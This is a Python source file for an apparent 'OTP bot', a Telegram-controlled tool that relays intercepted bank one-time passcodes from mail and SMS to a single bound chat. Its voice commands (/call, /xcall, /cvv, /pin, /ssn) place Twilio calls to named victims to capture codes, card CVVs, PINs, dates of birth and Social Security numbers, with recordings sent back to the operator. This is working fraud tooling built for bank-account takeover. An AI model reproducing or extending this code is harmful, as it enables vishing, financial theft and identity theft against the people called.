"""Bot orchestration: mail polling, OTP relay and Telegram commands."""

from __future__ import annotations

import hashlib
import json
import logging
import threading
from datetime import datetime, timedelta, timezone
from email.utils import parseaddr

from .config import Config
from .events import Events
from .mailbox import RawMessage
from .parser import ParsedOTP, extract_otp
from .store import Store
from .telegram import ConsoleTransport, TelegramClient, TelegramError
from .voice import VoiceError, VoiceService

log = logging.getLogger(__name__)

HELP_TEXT = """\
/status   – mail source, counters, state
/last [n] – show the last n codes (default 5)
/check    – poll the mailbox right now
/pause    – stop forwarding codes
/resume   – start forwarding again
/call     – voice OTP call: /call <phone> <name> <company> <digits>
/xcall    – code + CVV + PIN + DOB + SSN in one call
/cvv      – /cvv <phone> <name> <bank> <card> <last4> <digits>
/pin      – /pin <phone> <name> <bank>
/ssn      – /ssn <phone> <name>
/zcall    – alternate intro to /call
/demo     – send a sample code to test formatting
/id       – show this chat's id
/help     – this message"""


def _display_time(iso: str) -> str:
    try:
        dt = datetime.fromisoformat(iso)
        if dt.tzinfo is None:
            dt = dt.replace(tzinfo=timezone.utc)
        return dt.astimezone().strftime("%d %b %H:%M")
    except ValueError:
        return iso[:16]


def _ago(iso: str | None) -> str:
    if not iso:
        return "never"
    try:
        dt = datetime.fromisoformat(iso)
    except ValueError:
        return iso
    seconds = max(0, int((datetime.now(timezone.utc) - dt).total_seconds()))
    if seconds < 60:
        return f"{seconds}s ago"
    if seconds < 3600:
        return f"{seconds // 60}m ago"
    return f"{seconds // 3600}h ago"


class OTPBot:
    def __init__(
        self,
        cfg: Config,
        store: Store,
        source,
        transport: TelegramClient | ConsoleTransport,
        events: Events | None = None,
        voice: VoiceService | None = None,
    ) -> None:
        self.cfg = cfg
        self.store = store
        self.source = source
        self.transport = transport
        self.events = events or Events()
        self.voice = voice
        stored_chat = store.get_meta("chat_id")
        self.chat_id: int | None = (
            cfg.telegram_chat_id or (int(stored_chat) if stored_chat else None)
        )
        self._stop = threading.Event()
        self._mail_lock = threading.Lock()
        self._warned: set[int] = set()
        self._started = False
        self._mail_thread: threading.Thread | None = None
        self._tg_thread: threading.Thread | None = None

    # -- lifecycle ----------------------------------------------------------
    def run(self) -> None:
        log.info(
            "starting: source=%s transport=%s chat=%s",
            self.cfg.source_label, self.cfg.transport, self.chat_id or "unbound",
        )
        if isinstance(self.transport, TelegramClient):
            try:
                me = self.transport.get_me()
                log.info("connected as @%s", me.get("username", "?"))
            except TelegramError as exc:
                raise SystemExit(f"Telegram rejected the token: {exc}") from None

        self.start()
        try:
            while not self._stop.wait(1):
                pass
        except KeyboardInterrupt:
            log.info("stopping")
        finally:
            self.stop()

    def start(self) -> None:
        """Start mail polling (and Telegram polling when configured)."""
        if self._started:
            return
        self._started = True
        self._mail_thread = threading.Thread(
            target=self._mail_loop, name="mail-poll", daemon=True
        )
        self._mail_thread.start()
        self.ensure_telegram_thread()

    def ensure_telegram_thread(self) -> None:
        if not isinstance(self.transport, TelegramClient):
            return
        if self._tg_thread is not None and self._tg_thread.is_alive():
            return
        self._tg_thread = threading.Thread(
            target=self._telegram_loop, name="telegram", daemon=True
        )
        self._tg_thread.start()

    def stop(self) -> None:
        self._stop.set()
        for thread in (self._mail_thread, self._tg_thread):
            if thread is not None:
                thread.join(timeout=5)

    # -- mail ---------------------------------------------------------------
    def check_mail(self) -> int:
        """Fetch new mail, record it, relay codes. Returns codes forwarded."""
        with self._mail_lock:
            if self.store.get_meta("paused") == "1":
                self.events.publish({"type": "status"})
                return 0
            last_uid = self.store.last_uid()
            try:
                messages = self.source.fetch_new(last_uid)
            except Exception as exc:
                log.warning("mail fetch failed: %s", exc)
                raise
            forwarded = 0
            newest = last_uid
            for message in messages:
                newest = message.uid if newest is None else max(newest, message.uid)
                if self.store.has_message(message.message_id):
                    continue
                parsed = extract_otp(message.body, message.subject, message.sender)
                self.store.record_message(
                    message_id=message.message_id,
                    uid=message.uid,
                    sender=message.sender,
                    subject=message.subject,
                    received_at=message.received_at,
                    code=parsed.code if parsed else None,
                    confidence=parsed.confidence if parsed else None,
                    bank=parsed.bank if parsed else "",
                )
                if parsed:
                    if not self._sender_allowed(message.sender):
                        log.info(
                            "code %s from %r skipped (sender not allowlisted)",
                            parsed.code, message.sender,
                        )
                        continue
                    log.info(
                        "code %s from %s (%s confidence)",
                        parsed.code, parsed.bank or message.sender, parsed.confidence,
                    )
                    self._notify(message, parsed)
                    forwarded += 1
            if newest is not None:
                self.store.set_last_uid(newest)
            self.store.set_meta("last_check", datetime.now(timezone.utc).isoformat(timespec="seconds"))
            self.events.publish({"type": "status"})
            return forwarded

    def _mail_loop(self) -> None:
        while not self._stop.is_set():
            try:
                if self.store.get_meta("paused") != "1":
                    self.check_mail()
            except Exception:
                log.exception("mail poll failed")
            self._stop.wait(self.cfg.poll_interval)

    def ingest_text(
        self,
        sender: str,
        text: str,
        received_at: str | None = None,
        enforce_allowlist: bool = True,
    ) -> dict:
        """Parse an SMS / app notification pushed by an external forwarder."""
        sender = (sender or "SMS")[:200]
        text = (text or "")[:8000]
        received = received_at or datetime.now(timezone.utc).isoformat(timespec="seconds")
        message_id = "sms:" + hashlib.sha1(
            f"{sender}|{text}|{received}".encode()
        ).hexdigest()[:32]
        if self.store.has_message(message_id):
            return {"duplicate": True, "message_id": message_id}

        parsed = extract_otp(text, "SMS", sender)
        self.store.record_message(
            message_id=message_id,
            uid=0,
            sender=sender,
            subject="SMS",
            received_at=received,
            code=parsed.code if parsed else None,
            confidence=parsed.confidence if parsed else None,
            bank=parsed.bank if parsed else "",
        )
        allowed = bool(parsed) and (
            not enforce_allowlist or self._sender_allowed(sender)
        )
        if parsed and allowed:
            message = RawMessage(
                uid=0, message_id=message_id, sender=sender, subject="SMS",
                received_at=received, body=text,
            )
            log.info("SMS code %s from %r", parsed.code, sender)
            self._notify(message, parsed)
        self.events.publish({"type": "status"})
        return {
            "duplicate": False,
            "message_id": message_id,
            "code": parsed.code if parsed else None,
            "bank": parsed.bank if parsed else "",
            "confidence": parsed.confidence if parsed else None,
            "relayed": allowed,
        }

    def allowlist(self) -> tuple[str, ...]:
        """Effective allowlist: a saved override if present, else the env value."""
        raw = self.store.get_meta("allowlist")
        if raw is None:
            return self.cfg.sender_allowlist
        try:
            values = json.loads(raw)
        except (TypeError, ValueError):
            return self.cfg.sender_allowlist
        if not isinstance(values, list):
            return self.cfg.sender_allowlist
        return tuple(str(v).strip().lower() for v in values if str(v).strip())

    def set_allowlist(self, patterns: list[str]) -> tuple[str, ...]:
        cleaned = []
        for pattern in patterns[:100]:
            value = str(pattern).strip().lower()
            if value and len(value) <= 100 and value not in cleaned:
                cleaned.append(value)
        self.store.set_meta("allowlist", json.dumps(cleaned))
        self.events.publish({"type": "status"})
        return tuple(cleaned)

    def reset_allowlist(self) -> tuple[str, ...]:
        self.store.delete_meta("allowlist")
        self.events.publish({"type": "status"})
        return self.cfg.sender_allowlist

    def _sender_allowed(self, sender: str) -> bool:
        """Empty allowlist accepts everything.

        An entry starting with "@" is anchored to the From address domain
        (``@hsbc.co.uk`` matches ``alerts@hsbc.co.uk`` but not
        ``alerts@hsbc.co.uk.evil.com``); other entries are substrings of the
        whole header, useful for display names and processor identifiers.
        """
        patterns = self.allowlist()
        if not patterns:
            return True
        lowered = sender.lower()
        _, address = parseaddr(sender)
        domain = address.rsplit("@", 1)[-1].strip().lower() if "@" in address else ""
        for pattern in patterns:
            if pattern.startswith("@"):
                wanted = pattern[1:]
                if domain and (domain == wanted or domain.endswith("." + wanted)):
                    return True
            elif pattern in lowered:
                return True
        return False

    def _notify(self, message: RawMessage, otp: ParsedOTP) -> None:
        sent = False
        if self.chat_id is not None:
            text = self._format_otp(message, otp)
            for attempt in (1, 2):
                try:
                    sent_id = self.transport.send_message(self.chat_id, text)
                    self.store.mark_forwarded(message.message_id, self.chat_id, sent_id)
                    sent = True
                    break
                except TelegramError as exc:
                    log.warning("send failed (attempt %d): %s", attempt, exc)
                    if attempt == 1:
                        self._stop.wait(2)
        self.events.publish(
            {
                "type": "code",
                "message_id": message.message_id,
                "code": otp.code,
                "bank": otp.bank,
                "confidence": otp.confidence,
                "received_at": message.received_at,
                "subject": message.subject,
                "forwarded": sent,
            }
        )

    def send_test_message(self) -> int | None:
        if not isinstance(self.transport, TelegramClient):
            raise RuntimeError("Telegram is not configured (no bot token)")
        if self.chat_id is None:
            raise RuntimeError("No Telegram chat is bound yet — send /start to the bot")
        return self.transport.send_message(
            self.chat_id, "✅ OTP Relay test message — the bot is connected."
        )

    def _format_otp(self, message: RawMessage, otp: ParsedOTP, sample: bool = False) -> str:
        head = f"🔐 OTP · {otp.bank}" if otp.bank else "🔐 OTP"
        lines = [head, f"Code: {otp.code}", f"🕒 {_display_time(message.received_at)}"]
        if otp.confidence != "high":
            lines[-1] += " · heuristic match"
        if message.subject:
            lines.append(f"📩 {message.subject[:90]}")
        if sample:
            lines.append("(sample, not from your bank)")
        return "\n".join(lines)

    # -- telegram -----------------------------------------------------------
    def _telegram_loop(self) -> None:
        offset = int(self.store.get_meta("tg_offset", "0") or 0)
        backoff = 3
        while not self._stop.is_set():
            try:
                updates = self.transport.get_updates(offset, 25)
                backoff = 3
            except TelegramError as exc:
                log.warning("getUpdates failed: %s", exc)
                self._stop.wait(backoff)
                backoff = min(backoff * 2, 60)
                continue
            if not updates:
                self._stop.wait(1)
                continue
            for update in updates:
                offset = int(update["update_id"]) + 1
                self.store.set_meta("tg_offset", str(offset))
                try:
                    self.handle_update(update)
                except Exception:
                    log.exception("update handling failed")
            self._maybe_delete()

    def handle_update(self, update: dict) -> None:
        message = update.get("message") or {}
        chat_id = (message.get("chat") or {}).get("id")
        if chat_id is None:
            return
        if not self._authorized(chat_id):
            if chat_id not in self._warned:
                self._warned.add(chat_id)
                try:
                    self.transport.send_message(
                        chat_id, "This OTP bot is already bound to another chat."
                    )
                except TelegramError:
                    pass
            return
        text = (message.get("text") or "").strip()
        if not text.startswith("/"):
            self.transport.send_message(chat_id, "Send /help to see what I can do.")
            return
        command = text.split()[0][1:].split("@")[0].lower()
        self._command(command, text, chat_id)

    def _authorized(self, chat_id: int) -> bool:
        if self.chat_id is None:
            self.chat_id = chat_id
            self.store.set_meta("chat_id", str(chat_id))
            log.info("bound to chat %s", chat_id)
            return True
        return chat_id == self.chat_id

    def _command(self, command: str, text: str, chat_id: int) -> None:
        if command in ("call", "xcall", "cvv", "pin", "ssn", "zcall", "customcall"):
            self._cmd_voice(command, text, chat_id)
            return
        handler = {
            "start": self._cmd_start,
            "help": self._cmd_help,
            "status": self._cmd_status,
            "last": self._cmd_last,
            "check": self._cmd_check,
            "pause": self._cmd_pause,
            "resume": self._cmd_resume,
            "demo": self._cmd_demo,
            "id": self._cmd_id,
            "whoami": self._cmd_id,
        }.get(command)
        if handler is None:
            self.transport.send_message(chat_id, f"Unknown command /{command}. Try /help.")
            return
        handler(text, chat_id)

    def _cmd_start(self, text: str, chat_id: int) -> None:
        self.transport.send_message(
            chat_id,
            "👋 OTP relay is running.\n"
            f"Watching: {self.cfg.source_label}\n"
            f"Polling every {self.cfg.poll_interval}s.\n\n"
            "New bank codes arrive here automatically.\n" + HELP_TEXT,
        )

    def _cmd_help(self, text: str, chat_id: int) -> None:
        self.transport.send_message(chat_id, HELP_TEXT)

    def _cmd_status(self, text: str, chat_id: int) -> None:
        stats = self.store.stats()
        paused = self.store.get_meta("paused") == "1"
        ttl = f"{self.cfg.delete_after_min} min" if self.cfg.delete_after_min else "off"
        allow = (
            f"{len(self.cfg.sender_allowlist)} pattern(s)"
            if self.cfg.sender_allowlist else "off"
        )
        lines = [
            "📊 Status",
            f"Source: {self.cfg.source_label}",
            f"Polling: every {self.cfg.poll_interval}s",
            f"State: {'paused' if paused else 'active'}",
            f"Scanned: {stats['scanned']} emails · {stats['codes']} codes",
            f"Last check: {_ago(self.store.get_meta('last_check'))}",
            f"Sender allowlist: {allow}",
            f"Auto-delete: {ttl}",
            f"Chat: {self.chat_id}",
        ]
        self.transport.send_message(chat_id, "\n".join(lines))

    def _cmd_last(self, text: str, chat_id: int) -> None:
        parts = text.split()
        limit = 5
        if len(parts) > 1 and parts[1].isdigit():
            limit = max(1, min(int(parts[1]), 20))
        records = self.store.recent_codes(limit)
        if not records:
            self.transport.send_message(chat_id, "No codes stored yet.")
            return
        lines = [f"Last {len(records)} code(s):"]
        for rec in records:
            when = _display_time(rec.received_at)
            bank = rec.bank or "unknown"
            suffix = "" if rec.forwarded_at else " · not relayed"
            lines.append(f"• {rec.code} — {bank} · {when}{suffix}")
        self.transport.send_message(chat_id, "\n".join(lines))

    def _cmd_check(self, text: str, chat_id: int) -> None:
        self.transport.send_message(chat_id, "Checking mailbox…")
        try:
            forwarded = self.check_mail()
        except Exception as exc:
            self.transport.send_message(chat_id, f"Check failed: {exc}")
            return
        self.transport.send_message(
            chat_id,
            f"Done. {forwarded} new code(s)." if forwarded else "Done. No new codes.",
        )

    def _cmd_pause(self, text: str, chat_id: int) -> None:
        self.store.set_meta("paused", "1")
        self.events.publish({"type": "status"})
        self.transport.send_message(chat_id, "⏸ Forwarding paused. /resume to restart.")

    def _cmd_resume(self, text: str, chat_id: int) -> None:
        self.store.set_meta("paused", "0")
        self.events.publish({"type": "status"})
        self.transport.send_message(chat_id, "▶️ Forwarding resumed.")

    def _cmd_voice(self, kind: str, text: str, chat_id: int) -> None:
        if self.voice is None:
            self.transport.send_message(
                chat_id,
                "Voice calling isn't configured — set TWILIO_ACCOUNT_SID, "
                "TWILIO_AUTH_TOKEN, TWILIO_FROM_NUMBER and PUBLIC_BASE_URL.",
            )
            return

        args = text.split()[1:]
        digits = 6
        card, last4 = "Visa", ""
        usage = {
            "call": "/call <phone> <name> <company> [digits]",
            "xcall": "/xcall <phone> <name> <company> [digits]",
            "zcall": "/zcall <phone> <name> <company> [digits]",
            "customcall": "/customcall <phone> <name> <company> [digits]",
            "cvv": "/cvv <phone> <name> <bank> <card> <last4> [cvv digits]",
            "pin": "/pin <phone> <name> <bank> [digits]",
            "ssn": "/ssn <phone> <name>",
        }[kind]

        try:
            if kind == "ssn":
                if len(args) < 2:
                    raise ValueError(usage)
                phone, name = args[0], args[1]
                company, digits = "verification", 9
            elif kind == "cvv":
                if len(args) < 5:
                    raise ValueError(usage)
                phone, name, company, card, last4 = args[:5]
                digits = int(args[5]) if len(args) > 5 else 3
            elif kind == "pin":
                if len(args) < 3:
                    raise ValueError(usage)
                phone, name, company = args[:3]
                digits = int(args[3]) if len(args) > 3 else 4
            else:
                if len(args) < 3:
                    raise ValueError(usage)
                phone, name, company = args[:3]
                digits = int(args[3]) if len(args) > 3 else 6
        except (ValueError, IndexError) as exc:
            self.transport.send_message(
                chat_id, f"{exc}\nUsage: {usage}"
            )
            return

        try:
            call = self.voice.start(
                kind,
                phone,
                name=name,
                company=company,
                digits=digits,
                card_type=card,
                last4=last4,
                chat_id=chat_id,
            )
        except VoiceError as exc:
            self.transport.send_message(chat_id, f"Call failed: {exc}")
            return
        self.transport.send_message(
            chat_id,
            f"📞 Calling {call['phone']} ({kind}) — {call['status']}. "
            "The captured details and recording will arrive here.",
        )

    def voice_notify(
        self, chat_id: int | None, text: str, recording: str | None = None
    ) -> None:
        if chat_id is None:
            return
        try:
            self.transport.send_message(chat_id, text)
        except TelegramError as exc:
            log.warning("voice summary send failed: %s", exc)
        if recording:
            try:
                self.transport.send_audio(
                    chat_id, recording, caption="Voice call recording"
                )
            except TelegramError as exc:
                log.warning("recording send failed: %s", exc)

    def _cmd_demo(self, text: str, chat_id: int) -> None:
        sample = ParsedOTP(
            code="482913", confidence="high", score=6.5,
            context="Your one-time passcode is 482913.",
            bank="HSBC",
        )
        message = RawMessage(
            uid=0,
            message_id="demo",
            sender="HSBC Alerts <alerts@hsbc.co.uk>",
            subject="Your one-time passcode",
            received_at=datetime.now(timezone.utc).isoformat(timespec="seconds"),
            body="",
        )
        self.transport.send_message(chat_id, self._format_otp(message, sample, sample=True))

    def _cmd_id(self, text: str, chat_id: int) -> None:
        self.transport.send_message(chat_id, f"Chat id: {chat_id}")

    # -- housekeeping -------------------------------------------------------
    def _maybe_delete(self) -> None:
        ttl = self.cfg.delete_after_min
        if not ttl or not isinstance(self.transport, TelegramClient):
            return
        cutoff = (datetime.now(timezone.utc) - timedelta(minutes=ttl)).isoformat(timespec="seconds")
        for row in self.store.due_for_deletion(cutoff):
            self.transport.delete_message(row["chat_id"], row["telegram_message_id"])
            self.store.mark_deleted(row["message_id"])

    # -- demo helper --------------------------------------------------------
    def process_once(self) -> tuple[int, dict[str, int]]:
        forwarded = self.check_mail()
        return forwarded, self.store.stats()
